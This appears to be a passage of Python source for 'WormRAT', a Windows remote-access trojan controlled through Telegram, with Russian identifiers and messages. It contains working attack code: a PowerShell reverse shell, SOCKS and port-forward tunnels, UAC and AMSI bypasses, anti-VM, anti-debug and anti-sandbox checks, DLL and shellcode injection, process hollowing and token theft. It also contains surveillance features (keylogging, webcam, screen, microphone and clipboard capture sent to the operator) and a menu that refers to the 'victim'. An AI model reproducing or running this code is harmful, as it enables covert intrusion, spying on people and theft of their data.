def громкость(уровень=None):
    try:
        from ctypes import cast, POINTER
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
        devices = AudioUtilities.GetSpeakers()
        if hasattr(devices, "EndpointVolume"):
            volume = devices.EndpointVolume
        elif hasattr(devices, "Activate"):
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
        else:
            return "Ошибка: неизвестный API pycaw"
        if уровень is None:
            return f"громкость: {int(volume.GetMasterVolumeLevelScalar() * 100)}%"
        volume.SetMasterVolumeLevelScalar(float(уровень) / 100.0, None)
        return f"громкость: {уровень}%"
    except Exception as e:
        return f"Ошибка: {e}"

def яркость(уровень=None):
    try:
        import screen_brightness_control as sbc
        if уровень is None:
            return f"яркость: {sbc.get_brightness()}"
        sbc.set_brightness(int(уровень))
        return f"яркость: {уровень}%"
    except Exception as e:
        return f"Ошибка: {e}"

def получить_буфер():
    import win32clipboard
    win32clipboard.OpenClipboard()
    d = win32clipboard.GetClipboardData()
    win32clipboard.CloseClipboard()
    return str(d)[:4000]

def установить_буфер(текст):
    import win32clipboard
    win32clipboard.OpenClipboard()
    win32clipboard.EmptyClipboard()
    win32clipboard.SetClipboardText(текст)
    win32clipboard.CloseClipboard()
    return "готово"

def очистить_буфер():
    import win32clipboard
    win32clipboard.OpenClipboard()
    win32clipboard.EmptyClipboard()
    win32clipboard.CloseClipboard()
    return "готово"

# ============================================================
# ПРОЦЕССЫ / СЛУЖБЫ / РЕЕСТР / ЖЕЛЕЗО
# ============================================================
def процессы():
    try:
        r = subprocess.run(["tasklist", "/fo", "csv", "/nh"], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def убить_процесс(имя):
    try:
        if not имя.lower().endswith(".exe"):
            имя += ".exe"
        r = subprocess.run(["taskkill", "/F", "/IM", имя], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def запустить_процесс(путь):
    try:
        subprocess.Popen(путь)
        return f"запущено: {путь}"
    except Exception as e:
        return f"Ошибка: {e}"

def службы():
    try:
        r = subprocess.run(["sc", "query", "state=", "all"], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def служба_старт(имя):
    try:
        r = subprocess.run(["sc", "start", имя], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def служба_стоп(имя):
    try:
        r = subprocess.run(["sc", "stop", имя], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def реестр_чтение(путь, имя=None):
    try:
        import winreg
        if путь.startswith("HKLM"):
            root = winreg.HKEY_LOCAL_MACHINE
            путь = путь[5:].lstrip("\\")
        elif путь.startswith("HKCU"):
            root = winreg.HKEY_CURRENT_USER
            путь = путь[5:].lstrip("\\")
        else:
            return "❌ Формат: HKLM\\... или HKCU\\..."
        k = winreg.OpenKey(root, путь, 0, winreg.KEY_READ)
        if имя:
            знач, _ = winreg.QueryValueEx(k, имя)
            winreg.CloseKey(k)
            return f"{имя} = {знач}"
        результаты = []
        i = 0
        while True:
            try:
                имя_, знач_, _ = winreg.EnumValue(k, i)
                результаты.append(f"{имя_} = {знач_}")
                i += 1
            except OSError:
                break
        winreg.CloseKey(k)
        return "\n".join(результаты)[:4000] or "(пусто)"
    except Exception as e:
        return f"Ошибка: {e}"

def реестр_запись(путь, имя, знач, тип="REG_SZ"):
    try:
        import winreg
        if путь.startswith("HKLM"):
            root = winreg.HKEY_LOCAL_MACHINE
            путь = путь[5:].lstrip("\\")
        elif путь.startswith("HKCU"):
            root = winreg.HKEY_CURRENT_USER
            путь = путь[5:].lstrip("\\")
        else:
            return "❌ Формат: HKLM\\... или HKCU\\..."
        k = winreg.OpenKey(root, путь, 0, winreg.KEY_SET_VALUE)
        if тип == "REG_DWORD":
            winreg.SetValueEx(k, имя, 0, winreg.REG_DWORD, int(знач))
        else:
            winreg.SetValueEx(k, имя, 0, winreg.REG_SZ, знач)
        winreg.CloseKey(k)
        return f"✅ {путь}\\{имя} = {знач}"
    except Exception as e:
        return f"Ошибка: {e}"

def реестр_удаление(путь, имя):
    try:
        import winreg
        if путь.startswith("HKLM"):
            root = winreg.HKEY_LOCAL_MACHINE
            путь = путь[5:].lstrip("\\")
        elif путь.startswith("HKCU"):
            root = winreg.HKEY_CURRENT_USER
            путь = путь[5:].lstrip("\\")
        else:
            return "❌ Формат: HKLM\\... или HKCU\\..."
        k = winreg.OpenKey(root, путь, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(k, имя)
        winreg.CloseKey(k)
        return f"✅ удалено {путь}\\{имя}"
    except Exception as e:
        return f"Ошибка: {e}"

def батарея():
    try:
        import psutil
        b = psutil.sensors_battery()
        if not b:
            return "нет батареи"
        return f"заряд: {b.percent}% | питание: {'сеть' if b.power_plugged else 'батарея'} | осталось: {b.secsleft} сек"
    except Exception as e:
        return f"Ошибка: {e}"

def драйверы():
    try:
        r = subprocess.run(["driverquery"], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def аптайм():
    try:
        import psutil
        сек = int(time.time() - psutil.boot_time())
        дни = сек // 86400
        часы = (сек % 86400) // 3600
        минуты = (сек % 3600) // 60
        return f"аптайм: {дни}д {часы}ч {минуты}м ({сек} сек)"
    except Exception as e:
        return f"Ошибка: {e}"

def rdp_вкл():
    try:
        r1 = subprocess.run(
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f',
            shell=True, capture_output=True, timeout=15)
        r2 = subprocess.run(
            'netsh advfirewall firewall set rule group="remote desktop" new enable=Yes',
            shell=True, capture_output=True, timeout=15)
        return f"RDP: реестр {'ок' if r1.returncode == 0 else 'ошибка'}, файрвол {'ок' if r2.returncode == 0 else 'ошибка'}"
    except Exception as e:
        return f"Ошибка: {e}"

def rdp_выкл():
    try:
        r = subprocess.run(
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 1 /f',
            shell=True, capture_output=True, timeout=15)
        return "✅ RDP выключен" if r.returncode == 0 else "⚠️ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

# ============================================================
# СЕТЬ
# ============================================================
def пинг(хост):
    try:
        r = subprocess.run(["ping", "-n", "4", хост], capture_output=True, timeout=15)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def dns_lookup(хост):
    try:
        ips = socket.getaddrinfo(хост, 80)
        return "\n".join(sorted(set(i[4][0] for i in ips)))[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def traceroute(хост):
    try:
        r = subprocess.run(["tracert", "-d", хост], capture_output=True, timeout=60)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

_reverse_shell_проц = None

def reverse_shell(хост, порт):
    global _reverse_shell_проц
    try:
        ps = (
            f"$c = New-Object Net.Sockets.TCPClient('{хост}',{порт});"
            f"$s = $c.GetStream();"
            f"[byte[]]$b = 0..65535 | %{{0}};"
            f"$s.Write($b,0,$b.Length);"
            f"while(($i = $s.Read($b,0,$b.Length)) -ne 0){{"
            f"$d = (New-Object -Text.ASCIIEncoding).GetString($b,0,$i);"
            f"$r = (iex $d 2>&1 | Out-String);"
            f"$s.Write(([Text.Encoding]::ASCII.GetBytes($r)),0,$r.Length)"
            f"}}"
        )
        _reverse_shell_проц = subprocess.Popen(
            ["powershell", "-NoP", "-Command", ps],
            creationflags=0x08000000)
        return f"✅ Reverse shell → {хост}:{порт}"
    except Exception as e:
        return f"Ошибка: {e}"

_socks_sock = None

def socks_start(порт):
    global _socks_sock
    try:
        _socks_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        _socks_sock.bind(("0.0.0.0", int(порт)))
        _socks_sock.listen(5)
        def цикл():
            while _socks_sock:
                try:
                    conn, _ = _socks_sock.accept()
                    threading.Thread(target=_socks_handle, args=(conn,), daemon=True).start()
                except Exception:
                    break
        threading.Thread(target=цикл, daemon=True).start()
        return f"✅ SOCKS на 0.0.0.0:{порт}"
    except Exception as e:
        return f"Ошибка: {e}"

def _socks_handle(conn):
    try:
        conn.recv(262)
        conn.send(b"\x05\x00")
        data = conn.recv(4)
        mode = data[1]
        if mode == 1:
            addr = socket.inet_ntoa(conn.recv(4))
        elif mode == 3:
            l = conn.recv(1)[0]
            addr = conn.recv(l).decode()
        else:
            conn.close()
            return
        port = int.from_bytes(conn.recv(2), "big")
        remote = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        remote.connect((addr, port))
        conn.send(b"\x05\x00\x00\x01" + socket.inet_aton("0.0.0.0") + b"\x00\x00")
        def труба(a, b):
            try:
                while True:
                    d = a.recv(4096)
                    if not d:
                        break
                    b.send(d)
            except Exception:
                pass
        threading.Thread(target=труба, args=(conn, remote), daemon=True).start()
        threading.Thread(target=труба, args=(remote, conn), daemon=True).start()
    except Exception:
        conn.close()

def socks_stop():
    global _socks_sock
    if _socks_sock:
        try:
            _socks_sock.close()
        except Exception:
            pass
        _socks_sock = None
        return "⏹ SOCKS остановлен"
    return "не запущен"

_port_forward_sock = None

def port_forward_start(локальный_порт, удалённый_хост_порт):
    global _port_forward_sock
    try:
        хост, порт = удалённый_хост_порт.rsplit(":", 1)
        порт = int(порт)
        _port_forward_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        _port_forward_sock.bind(("0.0.0.0", int(локальный_порт)))
        _port_forward_sock.listen(5)
        def цикл():
            while _port_forward_sock:
                try:
                    conn, _ = _port_forward_sock.accept()
                    remote = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    remote.connect((хост, порт))
                    def труба(a, b):
                        try:
                            while True:
                                d = a.recv(4096)
                                if not d:
                                    break
                                b.send(d)
                        except Exception:
                            pass
                    threading.Thread(target=труба, args=(conn, remote), daemon=True).start()
                    threading.Thread(target=труба, args=(remote, conn), daemon=True).start()
                except Exception:
                    break
        threading.Thread(target=цикл, daemon=True).start()
        return f"✅ Port forward :{локальный_порт} → {хост}:{порт}"
    except Exception as e:
        return f"Ошибка: {e}"

def port_forward_stop():
    global _port_forward_sock
    if _port_forward_sock:
        try:
            _port_forward_sock.close()
        except Exception:
            pass
        _port_forward_sock = None
        return "⏹ port forward остановлен"
    return "не запущен"

def tor_start():
    try:
        subprocess.Popen(["tor"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return "✅ Tor запущен (если установлен)"
    except Exception as e:
        return f"Ошибка: {e}"

# ============================================================
# МЕДИА
# ============================================================
_screen_record_стоп = None

def screen_record_start(секунд=10):
    global _screen_record_стоп
    try:
        import cv2
        import numpy as np
        _screen_record_стоп = threading.Event()
        def запись():
            try:
                from PIL import ImageGrab
                четыре_код = cv2.VideoWriter_fourcc(*"mp4v")
                папка = _папка_данных()
                путь = os.path.join(папка, f"screen_{int(time.time())}.mp4")
                writer = None
                старт = time.time()
                while time.time() - старт < секунд and not _screen_record_стоп.is_set():
                    im = ImageGrab.grab()
                    frame = cv2.cvtColor(np.array(im), cv2.COLOR_RGB2BGR)
                    if writer is None:
                        h, w = frame.shape[:2]
                        writer = cv2.VideoWriter(путь, четыре_код, 10.0, (w, h))
                    writer.write(frame)
                    time.sleep(0.1)
                if writer:
                    writer.release()
                with open(путь, "rb") as f:
                    данные = f.read()
                tg_отправить_документ(данные, os.path.basename(путь), f"🎥 Запись {секунд} сек")
            except Exception as e:
                tg_отправить(f"❌ Ошибка записи экрана: {e}")
        threading.Thread(target=запись, daemon=True).start()
        return f"🎥 Запись экрана {секунд} сек..."
    except Exception as e:
        return f"Ошибка: {e}"

_webcam_record_стоп = None

def webcam_video_start(секунд=5):
    global _webcam_record_стоп
    try:
        import cv2
        _webcam_record_стоп = threading.Event()
        def запись():
            try:
                cap = cv2.VideoCapture(0)
                if not cap.isOpened():
                    tg_отправить("❌ Камера недоступна")
                    return
                четыре_код = cv2.VideoWriter_fourcc(*"mp4v")
                папка = _папка_данных()
                путь = os.path.join(папка, f"cam_{int(time.time())}.mp4")
                fps = 10.0
                writer = None
                старт = time.time()
                while time.time() - старт < секунд and not _webcam_record_стоп.is_set():
                    ok, frame = cap.read()
                    if not ok:
                        break
                    if writer is None:
                        h, w = frame.shape[:2]
                        writer = cv2.VideoWriter(путь, четыре_код, fps, (w, h))
                    writer.write(frame)
                    time.sleep(1 / fps)
                cap.release()
                if writer:
                    writer.release()
                with open(путь, "rb") as f:
                    данные = f.read()
                tg_отправить_документ(данные, os.path.basename(путь), f"📹 Вебка {секунд} сек")
            except Exception as e:
                tg_отправить(f"❌ Ошибка записи камеры: {e}")
        threading.Thread(target=запись, daemon=True).start()
        return f"📹 Запись камеры {секунд} сек..."
    except Exception as e:
        return f"Ошибка: {e}"

_clipboard_монитор = None

def clipboard_monitor_start():
    global _clipboard_монитор
    try:
        import win32clipboard
        _clipboard_монитор = threading.Event()
        последнее = [""]
        def цикл():
            while not _clipboard_монитор.is_set():
                try:
                    win32clipboard.OpenClipboard()
                    try:
                        d = str(win32clipboard.GetClipboardData())[:500]
                    except Exception:
                        d = ""
                    win32clipboard.CloseClipboard()
                    if d and d != последнее[0]:
                        последнее[0] = d
                        tg_отправить(f"📋 Буфер изменился:\n<pre>{html.escape(d)}</pre>")
                except Exception:
                    pass
                time.sleep(2)
        threading.Thread(target=цикл, daemon=True).start()
        return "👁 Монитор буфера запущен"
    except Exception as e:
        return f"Ошибка: {e}"

# ============================================================
# СТЕЛС
# ============================================================
def anti_vm():
    n = загрузить_нативный()
    if n:
        try:
            r = n.anti_vm()
            return f"VM-признаки: {r} (0 = чисто)"
        except Exception as e:
            return f"Ошибка native: {e}"
    признаки = []
    try:
        r = subprocess.run(["wmic", "computersystem", "get", "model"], capture_output=True, timeout=10)
        model = r.stdout.decode("cp866", "ignore").lower()
        for имя in ["virtualbox", "vmware", "virtual", "qemu", "xen", "parallels"]:
            if имя in model:
                признаки.append(f"model: {имя}")
    except Exception:
        pass
    try:
        import psutil
        for p in psutil.process_iter(["name"]):
            n = (p.info["name"] or "").lower()
            for vm in ["vbox", "vmware", "vmtoolsd", "qemu"]:
                if vm in n:
                    признаки.append(f"process: {n}")
    except Exception:
        pass
    return "признаки VM: " + (", ".join(признаки) if признаки else "не найдены")

def anti_debug():
    n = загрузить_нативный()
    if n:
        try:
            r = n.anti_debug()
            return f"отладка: {r} (0 = чисто)"
        except Exception as e:
            return f"Ошибка native: {e}"
    признаки = []
    try:
        if ctypes.windll.kernel32.IsDebuggerPresent():
            признаки.append("IsDebuggerPresent")
    except Exception:
        pass
    try:
        присутствует = ctypes.c_bool(False)
        ctypes.windll.kernel32.CheckRemoteDebuggerPresent(
            ctypes.windll.kernel32.GetCurrentProcess(), ctypes.byref(присутствует))
        if присутствует.value:
            признаки.append("CheckRemoteDebuggerPresent")
    except Exception:
        pass
    return "отладка: " + (", ".join(признаки) if признаки else "не обнаружена")

def anti_sandbox():
    признаки = []
    try:
        r = subprocess.run(["wmic", "computersystem", "get", "username"], capture_output=True, timeout=10)
        u = r.stdout.decode("cp866", "ignore").lower()
        for имя in ["sandbox", "malware", "test"]:
            if имя in u:
                признаки.append(f"user: {имя}")
    except Exception:
        pass
    try:
        r = subprocess.run(["tasklist"], capture_output=True, timeout=10)
        t = r.stdout.decode("cp866", "ignore").lower()
        for имя in ["sandboxie", "cuckoo", "vmware", "vbox"]:
            if имя in t:
                признаки.append(f"process: {имя}")
    except Exception:
        pass
    return "песочница: " + (", ".join(признаки) if признаки else "не обнаружена")

def masquerade():
    return "🎭 Маскировка: процесс уже работает как WormRAT-TG.exe"

def uac_bypass():
    try:
        r = subprocess.run(
            'reg add "HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command" /d "cmd /c start cmd" /f',
            shell=True, capture_output=True, timeout=15)
        r2 = subprocess.run(
            'reg add "HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command" /v DelegateExecute /t REG_SZ /d "" /f',
            shell=True, capture_output=True, timeout=15)
        return f"UAC bypass: {'ок' if r.returncode == 0 else 'ошибка'}"
    except Exception as e:
        return f"Ошибка: {e}"

def priv_esc():
    try:
        r = subprocess.run(["whoami", "/priv"], capture_output=True, timeout=10)
        return r.stdout.decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"

def token_steal():
    n = загрузить_нативный()
    if n:
        try:
            r = n.steal_token(0)
            return "✅ Steal token выполнен" if r else "❌ ошибка (нужен pid)"
        except Exception as e:
            return f"Ошибка native: {e}"
    return "🔑 Token steal — нужен wormrat.dll"

def amsi_bypass():
    n = загрузить_нативный()
    if n:
        try:
            if n.patch_amsi():
                return "✅ AMSI пропатчен (native)"
        except Exception:
            pass
    try:
        ps = (
            "$a = [Ref].Assembly.GetTypes() | ? {$_.Name -like '*AmsiUtils*'};"
            "$b = $a.GetField('amsiInitFailed','NonPublic,Static');"
            "$b.SetValue($null, $true);"
            "Write-Host 'AMSI bypass'"
        )
        r = subprocess.run(["powershell", "-NoP", "-Command", ps], capture_output=True, timeout=30)
        return r.stdout.decode("cp866", "ignore")[:4000] or "AMSI bypass (PowerShell fallback)"
    except Exception as e:
        return f"Ошибка: {e}"

def etw_patch():
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        return "✅ ETW пропатчен" if n.patch_etw() else "❌ ошибка ETW patch"
    except Exception as e:
        return f"Ошибка: {e}"

def unhook_ntdll():
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        return "✅ ntdll восстановлен" if n.unhook_ntdll() else "❌ ошибка unhook"
    except Exception as e:
        return f"Ошибка: {e}"

def hide_thread():
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        return "✅ поток скрыт от отладчика" if n.hide_thread() else "❌ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

def inject_dll(pid, dll_path):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        r = n.inject_dll(int(pid), dll_path.encode("utf-8"))
        return "✅ DLL инжектирована" if r else "❌ ошибка инъекции"
    except Exception as e:
        return f"Ошибка: {e}"

def inject_shellcode(pid, sc_hex):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        sc = bytes.fromhex(sc_hex)
        r = n.inject_shellcode(int(pid), sc, len(sc))
        return "✅ Шеллкод инжектирован" if r else "❌ ошибка инъекции"
    except Exception as e:
        return f"Ошибка: {e}"

def hollow_process(target_exe, payload_exe):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        r = n.hollow_process(target_exe.encode("utf-8"), payload_exe.encode("utf-8"))
        return "✅ Process hollowing выполнен" if r else "❌ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

def steal_token(pid):
    n = загрузить_нативный()
    if not n:
        return "❌ wormrat.dll не загружен"
    try:
        r = n.steal_token(int(pid))
        return "✅ Токен украден" if r else "❌ ошибка"
    except Exception as e:
        return f"Ошибка: {e}"

_watchdog_стоп = None

def watchdog_start():
    global _watchdog_стоп
    try:
        _watchdog_стоп = threading.Event()
        exe = _путь_exe()
        def цикл():
            while not _watchdog_стоп.is_set():
                try:
                    r = subprocess.run(["tasklist"], capture_output=True, timeout=10)
                    t = r.stdout.decode("cp866", "ignore").lower()
                    if os.path.basename(exe).lower() not in t:
                        subprocess.Popen([exe])
                except Exception:
                    pass
                time.sleep(30)
        threading.Thread(target=цикл, daemon=True).start()
        return "🐕 Watchdog запущен (проверка каждые 30 сек)"
    except Exception as e:
        return f"Ошибка: {e}"

def watchdog_stop():
    global _watchdog_стоп
    if _watchdog_стоп:
        _watchdog_стоп.set()
        _watchdog_стоп = None
        return "⏹ watchdog остановлен"
    return "не запущен"

# ============================================================
# АУДИО
# ============================================================
def проиграть_аудио(данные, имя):
    try:
        папка = _папка_данных()
        путь = os.path.join(папка, имя)
        with open(путь, "wb") as f:
            f.write(данные)
        расширение = os.path.splitext(имя)[1].lower()

        if расширение == ".wav":
            import winsound
            winsound.PlaySound(путь, winsound.SND_FILENAME | winsound.SND_ASYNC)
            return f"▶️ Играю WAV: {имя}"

        try:
            import pygame
            if not pygame.mixer.get_init():
                pygame.mixer.init()
            pygame.mixer.music.load(путь)
            pygame.mixer.music.play()
            return f"▶️ Играю {расширение}: {имя}"
        except Exception:
            pass

        try:
            subprocess.Popen(
                ["ffplay", "-nodisp", "-autoexit", путь],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return f"▶️ Играю через ffplay: {имя}"
        except Exception:
            pass

        return f"❌ Не смог проиграть {имя} (нужен pygame или ffplay)"
    except Exception as e:
        return f"❌ Ошибка: {e}"

def остановить_аудио():
    try:
        import winsound
        winsound.PlaySound(None, winsound.SND_PURGE)
    except Exception:
        pass
    try:
        import pygame
        pygame.mixer.music.stop()
    except Exception:
        pass
    return "⏹ остановлено"

def _записать_и_отправить(секунд):
    сообщение = tg_отправить(f"🎤 Запись {секунд} сек...\n0%")
    msg_id = сообщение.get("result", {}).get("message_id")
    def прогресс(текст):
        if msg_id:
            try:
                _tg_вызов("editMessageText", {
                    "chat_id": ЧАТ,
                    "message_id": msg_id,
                    "text": f"🎤 Запись {секунд} сек...\n{текст}",
                })
            except Exception:
                pass
    aud = записать_звук(секунд, прогресс=прогресс)
    if msg_id:
        try:
            _tg_вызов("deleteMessage", {"chat_id": ЧАТ, "message_id": msg_id})
        except Exception:
            pass
    if aud:
        tg_отправить_аудио(aud, f"🎤 {секунд} сек", rkb_главная())
    else:
        tg_отправить("❌ Не удалось записать звук", rkb_главная())

# ============================================================
# ОБРАБОТКА ТЕКСТА
# ============================================================
def обработать_текст(текст):
    т = текст.strip()

    # --- главное меню ---
    if т == "📸 Скриншот":
        img = сделать_скриншот()
        tg_отправить_фото(img, "📸 Скриншот", rkb_главная()) if img else tg_отправить("❌ Не удалось", rkb_главная())
        return
    if т == "📷 Вебка":
        img = сделать_фото_с_вебки()
        tg_отправить_фото(img, "📷 Вебка", rkb_главная()) if img else tg_отправить("❌ Камера недоступна", rkb_главная())
        return
    if т == "🎤 Звук":
        tg_отправить("🎤 Выбери длительность:", rkb_звук())
        return
    if т == "💻 Инфо":
        инфо = инфо_о_пк()
        tg_отправить(f"<pre>{html.escape(json.dumps(инфо, indent=2, ensure_ascii=False))}</pre>", rkb_главная())
        return
    if т == "📁 Файлы":
        tg_отправить("📁 <b>Файлы</b>", rkb_файлы())
        return
    if т == "⌨️ Команда":
        СОСТОЯНИЕ["ожидание"] = "cmd"
        tg_отправить("⌨️ Введи CMD-команду:", rkb_главная())
        return
    if т == "🖥 CMD":
        tg_отправить("🖥 <b>CMD</b>", rkb_cmd())
        return
    if т == "🖱 Управление":
        tg_отправить("🖱 <b>Управление</b>", rkb_управление())
        return
    if т == "🔑 Кейлоггер":
        tg_отправить("🔑 <b>Кейлоггер</b>", rkb_кейлоггер())
        return
    if т == "⚙️ Система":
        tg_отправить("⚙️ <b>Система</b>", rkb_система())
        return
    if т == "🌐 Сеть":
        tg_отправить("🌐 <b>Сеть</b>", rkb_сеть())
        return
    if т == "🎛 Эффекты":
        tg_отправить("🎛 <b>Эффекты</b>", rkb_эффекты())
        return
    if т == "📋 Буфер":
        tg_отправить("📋 <b>Буфер</b>", rkb_буфер())
        return
    if т == "🕶 Стелс":
        tg_отправить("🕶 <b>Стелс</b>", rkb_стелс())
        return
    if т == "🔄 Меню":
        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
        return
    if т == "⬅️ Назад":
        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
        return

    # --- файлы ---
    if т == "📂 Список":
        СОСТОЯНИЕ["ожидание"] = "ls"
        tg_отправить("📂 Введи путь (или пусто):", rkb_файлы())
        return
    if т == "⬆️ Перейти":
        СОСТОЯНИЕ["ожидание"] = "cd"
        tg_отправить("⬆️ Введи путь:", rkb_файлы())
        return
    if т == "⬇️ Скачать":
        СОСТОЯНИЕ["ожидание"] = "download"
        tg_отправить("⬇️ Введи путь к файлу:", rkb_файлы())
        return
    if т == "⬆️ Загрузить":
        СОСТОЯНИЕ["ожидание"] = "upload_path"
        tg_отправить("⬆️ Введи путь на цели:", rkb_файлы())
        return
    if т == "📥 Загрузить + запустить":
        СОСТОЯНИЕ["ожидание"] = "upload_run"
        tg_отправить("📥 Отправь файл (документ) — сохраню в Downloads и запущу.", rkb_файлы())
        return
    if т == "🗑 Удалить":
        СОСТОЯНИЕ["ожидание"] = "rm"
        tg_отправить("🗑 Введи путь для удаления:", rkb_файлы())
        return
    if т == "📁 Создать папку":
        СОСТОЯНИЕ["ожидание"] = "mkdir"
        tg_отправить("📁 Введи путь для создания:", rkb_файлы())
        return
    if т == "🖥 Диски":
        tg_отправить(f"<pre>{html.escape(список_дисков())}</pre>", rkb_файлы())
        return
    if т == "🔍 Поиск":
        СОСТОЯНИЕ["ожидание"] = "search"
        tg_отправить("🔍 Введи маску (например .txt):", rkb_файлы())
        return

    # --- звук ---
    if т == "🎤 5 сек":
        _записать_и_отправить(5)
        return
    if т == "🎤 10 сек":
        _записать_и_отправить(10)
        return
    if т == "🎤 30 сек":
        _записать_и_отправить(30)
        return
    if т == "🎤 60 сек":
        _записать_и_отправить(60)
        return
    if т == "🎤 Своё":
        СОСТОЯНИЕ["ожидание"] = "audio_custom"
        tg_отправить("✏️ Введи длительность в секундах (1-120):", rkb_звук())
        return

    # --- cmd ---
    if т == "📋 CMD справка":
        tg_отправить(
            "🖥 <b>CMD</b>\n\n"
            "Кнопка «🖥 CMD» внизу — откроет окно cmd на жертве.\n"
            "Кнопка «⌨️ Команда» — выполнит команду и вернёт вывод.\n\n"
            "Примеры команд:\n"
            "<code>ipconfig</code>\n"
            "<code>dir C:\\</code>\n"
            "<code>tasklist</code>\n"
            "<code>whoami</code>\n"
            "<code>systeminfo</code>",
            rkb_cmd())
        return
    if т == "🖥 Открыть cmd":
        tg_отправить(открыть_cmd(), rkb_cmd())
        return

    # --- управление ---
    if т == "🖱 ЛКМ":
        tg_отправить(клик_мыши("левая"), rkb_управление())
        return
    if т == "🖱 ПКМ":
        tg_отправить(клик_правой(), rkb_управление())
        return
    if т == "🔒 Блок мыши":
        tg_отправить(блокировать_мышь(True), rkb_управление())
        return
    if т == "🔓 Разблок мыши":
        tg_отправить(блокировать_мышь(False), rkb_управление())
        return
    if т == "🔒 Блок клавы":
        tg_отправить(блокировать_клаву(True), rkb_управление())
        return
    if т == "🔓 Разблок клавы":
        tg_отправить(блокировать_клаву(False), rkb_управление())
        return
    if т == "⌨️ Ввод текста":
        СОСТОЯНИЕ["ожидание"] = "kb_type"
        tg_отправить("⌨️ Введи текст для печати:", rkb_управление())
        return
    if т == "🖱 Движение":
        СОСТОЯНИЕ["ожидание"] = "mouse_move"
        tg_отправить("🖱 Введи x,y (например 500,300):", rkb_управление())
        return

    # --- кейлоггер ---
    if т == "▶️ Кейлоггер старт":
        tg_отправить(кейлог_старт(), rkb_кейлоггер())
        return
    if т == "⏹ Кейлоггер стоп":
        buf = кейлог_стоп()
        tg_отправить(
            f"🔑 Кейлоггер:\n<pre>{html.escape(buf[-4000:]) or '(пусто)'}</pre>",
            rkb_кейлоггер())
        return
    if т == "💾 Кейлоггер в файл":
        tg_отправить(кейлог_в_файл(), rkb_кейлоггер())
        return

    # --- система ---
    if т == "🔒 Блок экрана":
        tg_отправить(заблокировать_экран(), rkb_система())
        return
    if т == "🔄 Перезагрузка":
        tg_отправить(перезагрузить_пк(), rkb_система())
        return
    if т == "⏻ Выключение":
        tg_отправить(выключить_пк(), rkb_система())
        return
    if т == "❌ Отмена выключения":
        tg_отправить(отменить_выключение(), rkb_система())
        return
    if т == "🛏 Сон":
        tg_отправить(сон(), rkb_система())
        return
    if т == "🖥 Выкл. монитор":
        tg_отправить(выключить_монитор(), rkb_система())
        return
    if т == "💿 Открыть CD":
        tg_отправить(открыть_cd(), rkb_система())
        return
    if т == "💀 BSOD":
        tg_отправить(bsod(), rkb_система())
        return
    if т == "📌 Автозапуск x3":
        tg_отправить(автозапуск(), rkb_система())
        return
    if т == "📌 Убрать автозапуск":
        tg_отправить(убрать_автозапуск(), rkb_система())
        return
    if т == "📋 Список автозагрузки":
        tg_отправить(f"<pre>{html.escape(список_автозагрузки())}</pre>", rkb_система())
        return
    if т == "🗑 Самоудаление":
        самоудаление()
        return
    if т == "🧩 Процессы":
        tg_отправить(f"<pre>{html.escape(процессы())}</pre>", rkb_система())
        return
    if т == "🧩 Службы":
        tg_отправить(f"<pre>{html.escape(службы())}</pre>", rkb_система())
        return
    if т == "📝 Реестр чтение":
        СОСТОЯНИЕ["ожидание"] = "registry_read"
        tg_отправить("📝 Введи путь (HKLM\\... или HKCU\\...):", rkb_система())
        return
    if т == "📝 Реестр запись":
        СОСТОЯНИЕ["ожидание"] = "registry_write"
        tg_отправить("📝 Введи: путь|имя|значение (через |):", rkb_система())
        return
    if т == "📝 Реестр удалить":
        СОСТОЯНИЕ["ожидание"] = "registry_delete"
        tg_отправить("📝 Введи: путь|имя (через |):", rkb_система())
        return
    if т == "🔋 Батарея":
        tg_отправить(батарея(), rkb_система())
        return
    if т == "⚙ Драйверы":
